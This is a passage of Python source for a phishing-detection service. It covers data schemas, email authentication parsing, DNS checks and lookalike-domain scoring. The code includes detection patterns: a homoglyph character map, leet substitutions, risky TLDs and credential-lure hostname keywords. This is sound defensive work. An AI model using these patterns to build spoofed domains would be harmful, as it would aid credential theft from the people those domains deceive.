    reply_to_mismatch: bool = False
    return_path_mismatch: bool = False
    display_name_spoofing: bool = False
    spoofed_brand_in_display_name: str | None = None
    received_hops: list[ReceivedHop] = Field(default_factory=list)
    auth: AuthEvaluation = Field(default_factory=AuthEvaluation)
    extracted_links: list[ExtractedLink] = Field(default_factory=list)
    attachments: list[AttachmentInfo] = Field(default_factory=list)
    out_of_scope_executable_attachments: list[str] = Field(default_factory=list)
    text_body: str = ""
    html_body: str = ""
    forensic_flags: list[str] = Field(default_factory=list)
    latency_ms: float = 0.0
```

---

## `app/schemas/fusion.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field

from app.schemas.common import SeverityLevel, SignalStatus


class RadarMetrics(BaseModel):
    email_forensics: float = Field(default=0.0, ge=0.0, le=100.0)
    domain_consistency: float = Field(default=0.0, ge=0.0, le=100.0)
    nlp_coercion: float = Field(default=0.0, ge=0.0, le=100.0)
    visual_spoofing: float = Field(default=0.0, ge=0.0, le=100.0)
    credential_harvesting: float = Field(default=0.0, ge=0.0, le=100.0)


class EvidenceSignalItem(BaseModel):
    signal_id: str
    modality: str  # email | dns_auth | domain | nlp | web_behavior | vision | cross_modal
    status: SignalStatus
    weight: float
    contribution: float
    summary: str


class EvidenceConfidenceBoundary(BaseModel):
    """Differentiates detected malicious evidence from missing/undefined evidence (Synopsis 6.2)."""

    detected_malicious_count: int = 0
    clean_signal_count: int = 0
    missing_or_undefined_count: int = 0
    out_of_scope_count: int = 0
    modalities_evaluated: list[str] = Field(default_factory=list)
    modalities_missing: list[str] = Field(default_factory=list)
    evidence_completeness: float = Field(ge=0.0, le=1.0)
    calibrated_confidence: float = Field(ge=0.0, le=1.0)
    boundary_note: str = (
        "Missing or Undefined signals (e.g. absent SPF/DKIM or offline DNS/screenshot) "
        "are never treated as affirmative proof of legitimacy."
    )


class ThreatFusionResult(BaseModel):
    threat_score: int = Field(ge=0, le=100)
    severity: SeverityLevel
    primary_classification: str  # e.g. "Credential Harvesting Phishing" | "Brand Spoofing Attempt" | "Suspicious" | "Benign"
    corroboration_bonus: float = 0.0
    corroborated_factors: list[str] = Field(default_factory=list)
    radar_metrics: RadarMetrics = Field(default_factory=RadarMetrics)
    signals: list[EvidenceSignalItem] = Field(default_factory=list)
    confidence_boundary: EvidenceConfidenceBoundary
    threat_class_boundary_warnings: list[str] = Field(default_factory=list)
```

---

## `app/schemas/investigation.py`

```python
from __future__ import annotations

from datetime import datetime
from typing import Any

from pydantic import BaseModel, Field

from app.schemas.common import AnalystVerdict, JourneyType
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import EmailForensicsResult
from app.schemas.fusion import ThreatFusionResult
from app.schemas.nlp import NLPIntentResult
from app.schemas.story import AttackStoryResult
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult


class InvestigationJsonRequest(BaseModel):
    """JSON payload for URL, raw EML text, HTML snapshot, or multimodal analysis."""

    raw_eml: str | None = Field(default=None, description="Raw RFC 5322 .eml email content")
    target_url: str | None = Field(default=None, description="Suspicious URL to inspect")
    html_content: str | None = Field(default=None, description="Optional captured HTML DOM for static/offline inspection")
    screenshot_base64: str | None = Field(default=None, description="Optional base64-encoded PNG/JPEG webpage screenshot")
    analyst_notes: str | None = Field(default=None, description="Optional context submitted by analyst")
    enable_live_dns: bool = True
    enable_web_sandbox: bool = True
    enable_slm: bool = True


class InvestigationSummary(BaseModel):
    investigation_id: str
    created_at: datetime
    journey_type: JourneyType
    threat_score: int
    severity: str
    primary_classification: str
    subject_or_target: str
    verdict: AnalystVerdict
    total_latency_ms: float


class InvestigationReport(BaseModel):
    investigation_id: str
    created_at: datetime
    journey_type: JourneyType
    verdict: AnalystVerdict = AnalystVerdict.PENDING_TRIAGE
    analyst_notes: str | None = None

    email_forensics: EmailForensicsResult = Field(default_factory=EmailForensicsResult)
    domain_analysis: DomainAnalysisResult = Field(default_factory=DomainAnalysisResult)
    nlp_intent: NLPIntentResult = Field(default_factory=NLPIntentResult)
    web_sandbox: WebSandboxResult = Field(default_factory=WebSandboxResult)
    vision_analysis: VisionAnalysisResult = Field(default_factory=VisionAnalysisResult)
    threat_fusion: ThreatFusionResult
    attack_story: AttackStoryResult

    total_latency_ms: float
    within_latency_sla: bool
    latency_breakdown_ms: dict[str, float] = Field(default_factory=dict)


class VerdictUpdateRequest(BaseModel):
    verdict: AnalystVerdict
    analyst_notes: str | None = None
    analyst_id: str | None = "soc-analyst"


class VerdictUpdateResponse(BaseModel):
    investigation_id: str
    verdict: AnalystVerdict
    analyst_notes: str | None = None
    updated_at: datetime


class EvaluationResponse(BaseModel):
    status: str
    dataset_size: int
    metrics: dict[str, Any]
```

---

## `app/schemas/nlp.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field


class LinguisticSpan(BaseModel):
    category: str  # urgency | coercion | credential_prompt | financial_prompt
    phrase: str
    weight: float


class NLPIntentResult(BaseModel):
    present: bool = False
    model_backend: str = "calibrated_local_classifier"  # onnx_deberta | calibrated_local_classifier
    urgency_score: float = Field(default=0.0, ge=0.0, le=1.0)
    coercion_score: float = Field(default=0.0, ge=0.0, le=1.0)
    credential_prompt_score: float = Field(default=0.0, ge=0.0, le=1.0)
    financial_prompt_score: float = Field(default=0.0, ge=0.0, le=1.0)
    overall_nlp_risk: float = Field(default=0.0, ge=0.0, le=1.0)
    intent_label: str = "BENIGN_INFORMATIONAL"
    evidence_spans: list[LinguisticSpan] = Field(default_factory=list)
    latency_ms: float = 0.0
```

---

## `app/schemas/story.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field


class AttackStoryStage(BaseModel):
    stage_number: int
    stage_name: str
    concrete_evidence: str
    forensic_interpretation: str
    severity: str = "INFO"  # INFO | LOW | MEDIUM | HIGH | CRITICAL | UNDEFINED
    observed: bool = True


class EvidenceGraphNode(BaseModel):
    id: str
    label: str
    node_type: str  # sender | auth | message | link | domain | brand | form | action | objective
    risk_level: str = "INFO"
    metadata: dict[str, str | float | bool | None] = Field(default_factory=dict)


class EvidenceGraphEdge(BaseModel):
    source: str
    target: str
    relation: str
    suspicious: bool = False


class EvidenceGraph(BaseModel):
    nodes: list[EvidenceGraphNode] = Field(default_factory=list)
    edges: list[EvidenceGraphEdge] = Field(default_factory=list)


class AttackStoryResult(BaseModel):
    generator_backend: str = "deterministic_grounded"  # ollama_slm | deterministic_grounded
    model_name: str | None = None
    privacy_guaranteed_local: bool = True
    headline: str
    narrative_summary: str
    stages: list[AttackStoryStage] = Field(default_factory=list)
    evidence_graph: EvidenceGraph = Field(default_factory=EvidenceGraph)
    recommended_actions: list[str] = Field(default_factory=list)
    latency_ms: float = 0.0
```

---

## `app/schemas/vision.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field


class BoundingBox(BaseModel):
    x1: int
    y1: int
    x2: int
    y2: int


class BrandDetection(BaseModel):
    brand: str
    confidence: float = Field(ge=0.0, le=1.0)
    bbox: BoundingBox
    detector_source: str = "visual_heuristic"  # yolov8_onnx | visual_heuristic


class UIDetection(BaseModel):
    element_type: str  # login_form | password_field | username_field | login_button | qr_code
    confidence: float = Field(ge=0.0, le=1.0)
    bbox: BoundingBox
    detector_source: str = "visual_heuristic"


class VisionAnalysisResult(BaseModel):
    present: bool = False
    vision_backend: str = "visual_heuristic"  # yolov8_onnx | visual_heuristic | skipped
    image_width: int | None = None
    image_height: int | None = None
    brand_detections: list[BrandDetection] = Field(default_factory=list)
    ui_detections: list[UIDetection] = Field(default_factory=list)
    detected_primary_brand: str | None = None
    detected_brand_confidence: float = 0.0
    visual_crp_detected: bool = False
    brand_domain_mismatch: bool = False
    brand_domain_mismatch_reason: str | None = None
    annotated_screenshot_id: str | None = None
    annotated_screenshot_path: str | None = None
    latency_ms: float = 0.0
```

---

## `app/schemas/web.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field


class RedirectHop(BaseModel):
    step: int
    url: str
    status_code: int | None = None
    host: str | None = None
    registered_domain: str | None = None


class FormActionInfo(BaseModel):
    form_index: int
    raw_action: str
    resolved_action_url: str | None = None
    action_host: str | None = None
    action_registered_domain: str | None = None
    method: str = "GET"
    has_password_input: bool = False
    has_username_or_email_input: bool = False
    has_otp_or_pin_input: bool = False
    input_names: list[str] = Field(default_factory=list)
    submit_button_labels: list[str] = Field(default_factory=list)
    is_cross_domain_submission: bool = False
    diverges_from_brand_domain: bool = False


class WebSandboxResult(BaseModel):
    present: bool = False
    capture_status: str = "UNDEFINED"  # CAPTURED | STATIC_HTML | OFFLINE_SKIPPED | BLOCKED_POLICY | ERROR | UNDEFINED
    capture_error: str | None = None
    initial_url: str | None = None
    final_url: str | None = None
    final_host: str | None = None
    final_registered_domain: str | None = None
    page_title: str | None = None
    redirect_chain: list[RedirectHop] = Field(default_factory=list)
    cross_domain_redirect: bool = False
    is_credential_requiring_page: bool = False
    forms: list[FormActionInfo] = Field(default_factory=list)
    external_credential_submission: bool = False
    external_submission_targets: list[str] = Field(default_factory=list)
    screenshot_id: str | None = None
    screenshot_path: str | None = None
    page_text_snippet: str | None = None
    flags: list[str] = Field(default_factory=list)
    latency_ms: float = 0.0
```

---

## `app/services/__init__.py`

```python
"""Domain services for LookAlike multimodal phishing detection."""
```

---

## `app/services/auth_dns.py`

```python
from __future__ import annotations

import asyncio
import re

import dns.asyncresolver
import dns.exception

from app.core.config import get_settings
from app.schemas.common import AuthStatus
from app.schemas.email import AuthEvaluation

_STATUS_MAP = {
    "pass": AuthStatus.PASS,
    "fail": AuthStatus.FAIL,
    "hardfail": AuthStatus.FAIL,
    "softfail": AuthStatus.SOFTFAIL,
    "neutral": AuthStatus.NEUTRAL,
    "none": AuthStatus.NONE,
    "temperror": AuthStatus.TEMPERROR,
    "permerror": AuthStatus.PERMERROR,
}


def _parse_verdict(token: str | None) -> AuthStatus:
    if not token:
        return AuthStatus.UNDEFINED
    return _STATUS_MAP.get(token.strip().lower(), AuthStatus.UNDEFINED)


def parse_auth_headers(
    auth_results_headers: list[str],
    received_spf_headers: list[str],
    has_dkim_signature: bool,
) -> AuthEvaluation:
    """Parse RFC 8601 Authentication-Results & Received-SPF headers; missing -> Undefined."""
    evaluation = AuthEvaluation(header_auth_results_raw=auth_results_headers)

    for header in auth_results_headers:
        lowered = header.lower()
        spf_m = re.search(r"\bspf\s*=\s*(pass|fail|hardfail|softfail|neutral|none|temperror|permerror)", lowered)
        if spf_m and evaluation.spf == AuthStatus.UNDEFINED:
            evaluation.spf = _parse_verdict(spf_m.group(1))

        dkim_m = re.search(r"\bdkim\s*=\s*(pass|fail|neutral|none|temperror|permerror)", lowered)
        if dkim_m and evaluation.dkim == AuthStatus.UNDEFINED:
            evaluation.dkim = _parse_verdict(dkim_m.group(1))

        dmarc_m = re.search(r"\bdmarc\s*=\s*(pass|fail|bestguesspass|none|temperror|permerror)", lowered)
        if dmarc_m and evaluation.dmarc == AuthStatus.UNDEFINED:
            val = dmarc_m.group(1)
            evaluation.dmarc = AuthStatus.PASS if val == "bestguesspass" else _parse_verdict(val)

    # Fallback to Received-SPF if Authentication-Results lacked SPF
    if evaluation.spf == AuthStatus.UNDEFINED:
        for spf_hdr in received_spf_headers:
            m = re.match(r"^\s*(pass|fail|softfail|neutral|none|temperror|permerror)\b", spf_hdr.lower())
            if m:
                evaluation.spf = _parse_verdict(m.group(1))
                break

    if evaluation.dkim == AuthStatus.UNDEFINED and not has_dkim_signature:
        evaluation.notes.append("No DKIM-Signature or Authentication-Results DKIM verdict present (Undefined).")

    for proto, status in (("SPF", evaluation.spf), ("DKIM", evaluation.dkim), ("DMARC", evaluation.dmarc)):
        if status in {AuthStatus.FAIL, AuthStatus.SOFTFAIL}:
            evaluation.anomalies.append(f"{proto} authentication {status.value}")
        elif status == AuthStatus.UNDEFINED:
            evaluation.notes.append(f"{proto} verdict absent in headers; represented as Undefined.")

    return evaluation


async def enrich_with_dns_records(
    evaluation: AuthEvaluation,
    sender_domain: str | None,
    enable_live_dns: bool = True,
) -> AuthEvaluation:
    """Perform bounded-timeout async DNS TXT lookups for SPF and DMARC with graceful offline fallback."""
    settings = get_settings()
    if not sender_domain or not enable_live_dns or not settings.dns_lookup_enabled:
        return evaluation

    resolver = dns.asyncresolver.Resolver(configure=True)
    resolver.lifetime = settings.dns_timeout_seconds
    resolver.timeout = settings.dns_timeout_seconds

    async def _query_txt(qname: str) -> list[str]:
        answers = await asyncio.wait_for(
            resolver.resolve(qname, "TXT"),
            timeout=settings.dns_timeout_seconds,
        )
        return [b"".join(rdata.strings).decode("utf-8", errors="ignore") for rdata in answers]

    try:
        evaluation.dns_lookup_performed = True
        spf_txts, dmarc_txts = await asyncio.gather(
            _query_txt(sender_domain),
            _query_txt(f"_dmarc.{sender_domain}"),
            return_exceptions=True,
        )

        if isinstance(spf_txts, list):
            for txt in spf_txts:
                if txt.lower().startswith("v=spf1"):
                    evaluation.spf_dns_record = txt
                    break
            if not evaluation.spf_dns_record:
                evaluation.anomalies.append(f"Domain {sender_domain} publishes no SPF DNS TXT record.")
        elif isinstance(spf_txts, Exception):
            evaluation.notes.append(f"SPF DNS lookup unavailable ({type(spf_txts).__name__}).")

        if isinstance(dmarc_txts, list):
            for txt in dmarc_txts:
                if txt.lower().startswith("v=dmarc1"):
                    evaluation.dmarc_dns_record = txt
                    break
            if not evaluation.dmarc_dns_record:
                evaluation.anomalies.append(f"Domain {sender_domain} publishes no DMARC policy (_dmarc).")
        elif isinstance(dmarc_txts, Exception):
            evaluation.notes.append(f"DMARC DNS lookup unavailable ({type(dmarc_txts).__name__}).")

    except (dns.exception.DNSException, asyncio.TimeoutError, OSError) as exc:
        evaluation.dns_lookup_error = str(exc) or type(exc).__name__
        evaluation.notes.append("Live DNS lookup timed out or offline; relying on header evidence.")

    return evaluation
```

---

## `app/services/domain_analyzer.py`

```python
from __future__ import annotations

import ipaddress
import json
import math
import re
from functools import lru_cache
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

import tldextract

from app.core.config import get_settings
from app.core.logging import measure_latency_ms
from app.schemas.domain import (
    DomainAnalysisResult,
    DomainRecordDetail,
    EmailUrlConsistencyResult,
    TyposquatMatch,
)
from app.schemas.email import EmailForensicsResult

# Offline-safe TLD extractor (never attempts live PSL HTTP fetch on startup)
_TLD_EXTRACTOR = tldextract.TLDExtract(suffix_list_urls=(), cache_dir=None)

# Confusable Unicode characters frequently used in IDN homoglyph attacks
HOMOGLYPH_MAP: dict[str, str] = {
    "\u0430": "a",  # Cyrillic a
    "\u0435": "e",  # Cyrillic e
    "\u043e": "o",  # Cyrillic o
    "\u0440": "p",  # Cyrillic r -> p
    "\u0441": "c",  # Cyrillic s -> c
    "\u0443": "y",  # Cyrillic u -> y
    "\u0445": "x",  # Cyrillic h -> x
    "\u0456": "i",  # Cyrillic i
    "\u0458": "j",  # Cyrillic j
    "\u04bb": "h",  # Cyrillic shha
    "\u03b1": "a",  # Greek alpha
    "\u03bf": "o",  # Greek omicron
    "\u03c1": "p",  # Greek rho
    "\u03b5": "e",  # Greek epsilon
    "\u03b9": "i",  # Greek iota
    "\u0131": "i",  # Turkish dotless i
    "\u0261": "g",  # Latin script g
}

LEET_MAP = str.maketrans({"0": "o", "1": "l", "3": "e", "4": "a", "5": "s", "7": "t", "8": "b"})

RISKY_TLDS = {
    "xyz", "top", "club", "online", "site", "info", "icu", "vip", "work",
    "click", "link", "live", "rest", "tk", "ml", "ga", "cf", "gq", "ru",
    "su", "buzz", "fit", "loan", "win", "bid", "support", "security",
}

AUTH_KEYWORDS = {
    "login", "signin", "sign-in", "auth", "verify", "verification", "secure",
    "security", "account", "update", "billing", "portal", "support", "confirm",
    "webmail", "sso", "recovery", "unlock", "password", "mfa", "alert",
}


class BrandEntry:
    def __init__(self, name: str, aliases: list[str], official_domains: list[str]) -> None:
        self.name = name
        self.aliases = [a.lower() for a in aliases]
        self.official_domains = [d.lower() for d in official_domains]
        self.official_registered_domains = {extract_registered_domain(d) for d in self.official_domains}


@lru_cache(maxsize=1)
def load_brand_registry(path_str: str | None = None) -> list[BrandEntry]:
    settings = get_settings()
    path = Path(path_str) if path_str else settings.resolved_brands_path()
    if not path.exists():
        return []
    raw: dict[str, Any] = json.loads(path.read_text(encoding="utf-8"))
    entries = []
    for item in raw.get("brands", []):
        entries.append(
            BrandEntry(
                name=item["name"],
                aliases=item.get("aliases", []),
                official_domains=item.get("official_domains", []),
            )
        )
    return entries


def extract_host(url_or_domain: str) -> str:
    value = url_or_domain.strip()
    if "://" in value:
        parsed = urlparse(value)
        return (parsed.hostname or "").lower().strip(".")
    if "@" in value and "/" not in value:
        return value.rsplit("@", 1)[-1].lower().strip(".")
    host_part = value.split("/")[0].split(":")[0]
    return host_part.lower().strip(".")


def extract_domain_parts(host_or_url: str) -> tuple[str, str, str, str]:
    """Return (host, subdomain, registered_domain, tld)."""
    host = extract_host(host_or_url)
    if not host:
        return "", "", "", ""
    try:
        ipaddress.ip_address(host)
        return host, "", host, ""
    except ValueError:
        pass
    ext = _TLD_EXTRACTOR(host)
    registered = f"{ext.domain}.{ext.suffix}".strip(".") if ext.suffix else ext.domain
    return host, ext.subdomain, registered.lower(), ext.suffix.lower()


def extract_registered_domain(host_or_url: str) -> str:
    _, _, reg, _ = extract_domain_parts(host_or_url)
    return reg


def damerau_levenshtein(a: str, b: str) -> int:
    la, lb = len(a), len(b)
    if la == 0:
        return lb
    if lb == 0:
        return la
    dp = [[0] * (lb + 1) for _ in range(la + 1)]
    for i in range(la + 1):
        dp[i][0] = i
    for j in range(lb + 1):
        dp[0][j] = j
    for i in range(1, la + 1):
        for j in range(1, lb + 1):
            cost = 0 if a[i - 1] == b[j - 1] else 1
            dp[i][j] = min(
                dp[i - 1][j] + 1,
                dp[i][j - 1] + 1,
                dp[i - 1][j - 1] + cost,
            )
            if i > 1 and j > 1 and a[i - 1] == b[j - 2] and a[i - 2] == b[j - 1]:
                dp[i][j] = min(dp[i][j], dp[i - 2][j - 2] + cost)
    return dp[la][lb]


def shannon_entropy(text: str) -> float:
    if not text:
        return 0.0
    freq: dict[str, int] = {}
    for ch in text:
        freq[ch] = freq.get(ch, 0) + 1
    length = len(text)
    return round(-sum((c / length) * math.log2(c / length) for c in freq.values()), 3)


def normalize_homoglyphs(text: str) -> tuple[str, bool]:
    changed = False
    out = []
    for ch in text:
        if ch in HOMOGLYPH_MAP:
            out.append(HOMOGLYPH_MAP[ch])
            changed = True
        else:
            out.append(ch)
    normalized = "".join(out)
    # Also check punycode decoding if xn-- label exists
    if "xn--" in normalized:
        try:
            decoded = normalized.encode("ascii").decode("idna")
            if decoded != normalized:
                return normalize_homoglyphs(decoded)[0], True
        except Exception:
            pass
    return normalized, changed


def detect_brand_in_text(text: str, brands: list[BrandEntry] | None = None) -> str | None:
    if not text:
        return None
    brands = brands or load_brand_registry()
    lowered = text.lower()
    for brand in brands:
        for alias in sorted(brand.aliases, key=len, reverse=True):
            if re.search(rf"\b{re.escape(alias)}\b", lowered):
                return brand.name
    return None


def match_typosquat_or_lookalike(
    host: str, registered_domain: str, brands: list[BrandEntry] | None = None
) -> TyposquatMatch | None:
    if not registered_domain:
        return None
    brands = brands or load_brand_registry()

    # Check exact official domain first
    for brand in brands:
        if host in brand.official_domains or registered_domain in brand.official_registered_domains:
            return TyposquatMatch(
                inspected_domain=registered_domain,
                target_brand=brand.name,
                official_domain=brand.official_domains[0],
                technique="exact_official",
                edit_distance=0,
                similarity_score=1.0,
                is_lookalike=False,
            )

    norm_host, has_homoglyph = normalize_homoglyphs(host)
    norm_reg = extract_registered_domain(norm_host) if has_homoglyph else registered_domain
    norm_label = norm_reg.split(".")[0] if "." in norm_reg else norm_reg
    leet_label = norm_label.translate(LEET_MAP).replace("rn", "m").replace("vv", "w")
    full_host_clean = norm_host.translate(LEET_MAP)

    best_match: TyposquatMatch | None = None
    best_sim = 0.0

    for brand in brands:
        for official in brand.official_domains:
            official_reg = extract_registered_domain(official)
            official_label = official_reg.split(".")[0]
            if len(official_label) < 3:
                continue

            # 1. Homoglyph / Punycode exact spoof
            if has_homoglyph and (norm_reg == official_reg or norm_label == official_label):
                return TyposquatMatch(
                    inspected_domain=registered_domain,
                    target_brand=brand.name,
                    official_domain=official_reg,
                    technique="punycode" if "xn--" in host else "homoglyph",
                    edit_distance=0,
                    similarity_score=0.98,
                    is_lookalike=True,
                )

            # 2. Combosquatting: brand keyword/alias + auth keyword or extra suffix in host/domain
            # e.g. secure-update365.net, login-microsoft-portal.xyz, portal-verification365.net
            for alias in brand.aliases:
                compact_alias = alias.replace(" ", "")
                if len(compact_alias) >= 4 and (
                    compact_alias in full_host_clean or compact_alias in leet_label
                ):
                    sim = 0.90 if any(k in full_host_clean for k in AUTH_KEYWORDS) else 0.82
                    if sim > best_sim:
                        best_sim = sim
                        best_match = TyposquatMatch(
                            inspected_domain=registered_domain,
                            target_brand=brand.name,
                            official_domain=official_reg,
                            technique="combosquat",
                            edit_distance=damerau_levenshtein(norm_label, official_label),
                            similarity_score=sim,
                            is_lookalike=True,
                        )

            # 3. Levenshtein / Leet typosquatting against official label
            for candidate_label in {norm_label, leet_label}:
                dist = damerau_levenshtein(candidate_label, official_label)
                max_len = max(len(candidate_label), len(official_label), 1)
                sim = round(1.0 - (dist / max_len), 3)
                threshold = 1 if len(official_label) <= 5 else 2
                if 0 < dist <= threshold and sim >= 0.65:
                    if sim > best_sim:
                        best_sim = sim
                        best_match = TyposquatMatch(
                            inspected_domain=registered_domain,
                            target_brand=brand.name,
                            official_domain=official_reg,
                            technique="levenshtein",
                            edit_distance=dist,
                            similarity_score=sim,
                            is_lookalike=True,
                        )

    return best_match


def analyze_single_domain(url_or_domain: str, brands: list[BrandEntry] | None = None) -> DomainRecordDetail:
    brands = brands or load_brand_registry()
    raw = url_or_domain.strip()
    parsed = urlparse(raw) if "://" in raw else None
    has_at_obfuscation = bool(parsed and "@" in (parsed.netloc or ""))

    host, subdomain, registered, tld = extract_domain_parts(raw)
    is_ip = False
    try:
        if host:
            ipaddress.ip_address(host)
            is_ip = True
    except ValueError:
        pass

    _, has_homoglyph = normalize_homoglyphs(host)
    has_punycode = "xn--" in host
    sub_clean = subdomain.replace(".", "")
    sub_entropy = shannon_entropy(sub_clean)
    high_entropy_sub = (len(sub_clean) >= 12 and sub_entropy >= 3.4) or subdomain.count(".") >= 3
    risky_tld = tld in RISKY_TLDS

    typo = None if is_ip else match_typosquat_or_lookalike(host, registered, brands)

    risk = 0.0
    flags: list[str] = []

    if is_ip:
        risk += 0.55
        flags.append("ip_literal_host")
    if has_at_obfuscation:
        risk += 0.45
        flags.append("url_at_symbol_obfuscation")
    if has_punycode:
        risk += 0.35
        flags.append("idn_punycode_domain")
    if has_homoglyph:
        risk += 0.45
        flags.append("unicode_homoglyph_detected")
    if high_entropy_sub:
        risk += 0.25
        flags.append(f"high_entropy_or_deep_subdomain(H={sub_entropy})")
    if risky_tld:
        risk += 0.20
        flags.append(f"elevated_risk_tld(.{tld})")
    if typo and typo.is_lookalike:
        risk += 0.55 if typo.technique in {"homoglyph", "punycode", "levenshtein"} else 0.45
        flags.append(
            f"lookalike_brand({typo.target_brand}, technique={typo.technique}, dist={typo.edit_distance})"
        )
    elif not typo and any(k in host for k in ("365", "verification", "secure-update", "auth-portal")):
        risk += 0.25
        flags.append("suspicious_credential_lure_hostname")

    return DomainRecordDetail(
        url_or_domain=raw,
        host=host,
        subdomain=subdomain or None,
        registered_domain=registered,
        tld=tld or None,
        subdomain_entropy=sub_entropy,
        high_entropy_subdomain=high_entropy_sub,
        is_ip_literal=is_ip,
        has_punycode=has_punycode,
        has_homoglyph=has_homoglyph,
        has_at_obfuscation=has_at_obfuscation,
        risky_tld=risky_tld,
        typosquat_match=typo,
        domain_risk_score=round(min(risk, 1.0), 3),
        flags=flags,
    )


def analyze_domains_and_consistency(
    email_result: EmailForensicsResult | None = None,
    target_url: str | None = None,
    final_landing_url: str | None = None,
) -> DomainAnalysisResult:
    """Analyze sender domain, extracted email URLs, target URL, and Email-to-URL consistency."""
    with measure_latency_ms() as timer:
        brands = load_brand_registry()
        sender_detail: DomainRecordDetail | None = None
        url_details: list[DomainRecordDetail] = []
        seen_urls: set[str] = set()
        flags: list[str] = []

        if email_result and email_result.present and email_result.from_info.domain:
            sender_detail = analyze_single_domain(email_result.from_info.domain, brands)
            flags.extend(f"sender:{f}" for f in sender_detail.flags)

        candidates: list[str] = []
        if target_url:
            candidates.append(target_url)
        if final_landing_url and final_landing_url != target_url:
            candidates.append(final_landing_url)
        if email_result and email_result.present:
            for link in email_result.extracted_links[:25]:
                candidates.append(link.url)

        for url in candidates:
            if url not in seen_urls:
                seen_urls.add(url)
                detail = analyze_single_domain(url, brands)
                url_details.append(detail)
                for f in detail.flags:
                    if f not in flags:
                        flags.append(f)

        primary_target = url_details[0] if url_details else None
        if final_landing_url:
            for d in url_details:
                if d.url_or_domain == final_landing_url:
                    primary_target = d
                    break

        # Email-to-URL Consistency Check (Synopsis Section 2.1 & 6.2)
        consistency = EmailUrlConsistencyResult()
        if email_result and email_result.present:
            consistency.evaluated = True
            sender_reg = email_result.from_info.registered_domain
            consistency.sender_domain = sender_reg
            claimed_brand = email_result.spoofed_brand_in_display_name or detect_brand_in_text(
                f"{email_result.from_info.display_name or ''} {email_result.subject or ''}",
                brands,
            )
            consistency.sender_claimed_brand = claimed_brand

            dest_reg = primary_target.registered_domain if primary_target else None
            consistency.destination_domain = dest_reg

            anchor_mismatches = sum(1 for link in email_result.extracted_links if link.anchor_href_mismatch)
            consistency.anchor_text_mismatch_count = anchor_mismatches
            if anchor_mismatches > 0:
                consistency.findings.append(
                    f"{anchor_mismatches} link(s) display a misleading anchor host different from their href target."
                )

            if sender_reg and dest_reg and sender_reg != dest_reg:
                # Check if both belong to the same official brand before flagging
                same_brand = False
                for brand in brands:
                    if (
                        sender_reg in brand.official_registered_domains
                        and dest_reg in brand.official_registered_domains
                    ):
                        same_brand = True
                        break
                if not same_brand:
                    consistency.sender_to_url_domain_mismatch = True
                    consistency.findings.append(
                        f"Sender domain ({sender_reg}) diverges from destination URL domain ({dest_reg})."
                    )

            if claimed_brand and dest_reg:
                brand_entry = next((b for b in brands if b.name == claimed_brand), None)
                if brand_entry and dest_reg not in brand_entry.official_registered_domains:
                    consistency.brand_to_destination_mismatch = True
                    consistency.findings.append(
                        f"Claimed/displayed brand '{claimed_brand}' does not match destination domain ({dest_reg})."
                    )

            if (
                consistency.anchor_text_mismatch_count > 0
                or consistency.sender_to_url_domain_mismatch
                or consistency.brand_to_destination_mismatch
            ):
                consistency.consistency_status = "MISMATCH_DETECTED"
                flags.append("email_to_url_consistency_mismatch")
            elif dest_reg:
                consistency.consistency_status = "CONSISTENT"
            else:
                consistency.consistency_status = "UNDEFINED"

        all_scores = [d.domain_risk_score for d in url_details]
        if sender_detail:
            all_scores.append(sender_detail.domain_risk_score)
        max_risk = max(all_scores) if all_scores else 0.0
        if consistency.consistency_status == "MISMATCH_DETECTED":
            max_risk = max(max_risk, 0.65)

        return DomainAnalysisResult(
            present=bool(sender_detail or url_details),
            sender_domain_detail=sender_detail,
            url_domains=url_details,
            primary_target_domain=primary_target,
            email_url_consistency=consistency,
            max_domain_risk_score=round(min(max_risk, 1.0), 3),
            flags=flags,
            latency_ms=timer["ms"],
        )
```

---

## `app/services/email_forensics.py`

```python
from __future__ import annotations

import hashlib
import re
from email import policy
from email.parser import BytesParser
from email.utils import parseaddr
from pathlib import Path
from urllib.parse import urlparse

from bs4 import BeautifulSoup

from app.core.logging import measure_latency_ms
from app.core.security import DANGEROUS_EXECUTABLE_EXTENSIONS
from app.schemas.email import (
    AttachmentInfo,
    EmailAddressInfo,
    EmailForensicsResult,
    ExtractedLink,
    ReceivedHop,
)
from app.services.auth_dns import enrich_with_dns_records, parse_auth_headers
from app.services.domain_analyzer import (
    detect_brand_in_text,
    extract_host,
    extract_registered_domain,
    load_brand_registry,
)

URL_REGEX = re.compile(r"https?://[^\s<>'\"()\[\]]+", re.IGNORECASE)
EMAIL_IN_TEXT_REGEX = re.compile(r"[A-Za-z0-9._%+-]+@([A-Za-z0-9.-]+\.[A-Za-z]{2,})")


def _parse_address_field(raw_value: str | None) -> EmailAddressInfo:
    if not raw_value:
        return EmailAddressInfo()
    display_name, addr = parseaddr(raw_value)
    display_name = display_name.strip() or None
    addr = addr.strip().lower() or None
    if not addr or "@" not in addr:
        return EmailAddressInfo(display_name=display_name, address=addr)
    local_part, domain = addr.rsplit("@", 1)
    return EmailAddressInfo(
        display_name=display_name,
        address=addr,
        local_part=local_part,
        domain=domain,
        registered_domain=extract_registered_domain(domain) or None,
    )


def _parse_received_hops(headers: list[str]) -> list[ReceivedHop]:
    hops: list[ReceivedHop] = []
    for idx, raw in enumerate(reversed(headers), start=1):
        from_m = re.search(r"\bfrom\s+([^\s(;]+)", raw, re.IGNORECASE)
        by_m = re.search(r"\bby\s+([^\s(;]+)", raw, re.IGNORECASE)
        ts = raw.rsplit(";", 1)[-1].strip() if ";" in raw else None
        hops.append(
            ReceivedHop(
                hop_index=idx,
                raw=" ".join(raw.split()),
                from_host=from_m.group(1) if from_m else None,
                by_host=by_m.group(1) if by_m else None,
                timestamp=ts,
            )
        )
    return hops


def _extract_links_from_bodies(text_body: str, html_body: str) -> list[ExtractedLink]:
    links: list[ExtractedLink] = []
    seen_pairs: set[tuple[str, str | None]] = set()

    if html_body:
        soup = BeautifulSoup(html_body, "html.parser")
        for tag in soup.find_all("a", href=True):
            href = (tag.get("href") or "").strip()
            if not href.lower().startswith(("http://", "https://")):
                continue
            anchor_text = " ".join(tag.get_text(" ", strip=True).split()) or None
            url_host = extract_host(href) or None
            url_reg = extract_registered_domain(href) or None

            claimed_host: str | None = None
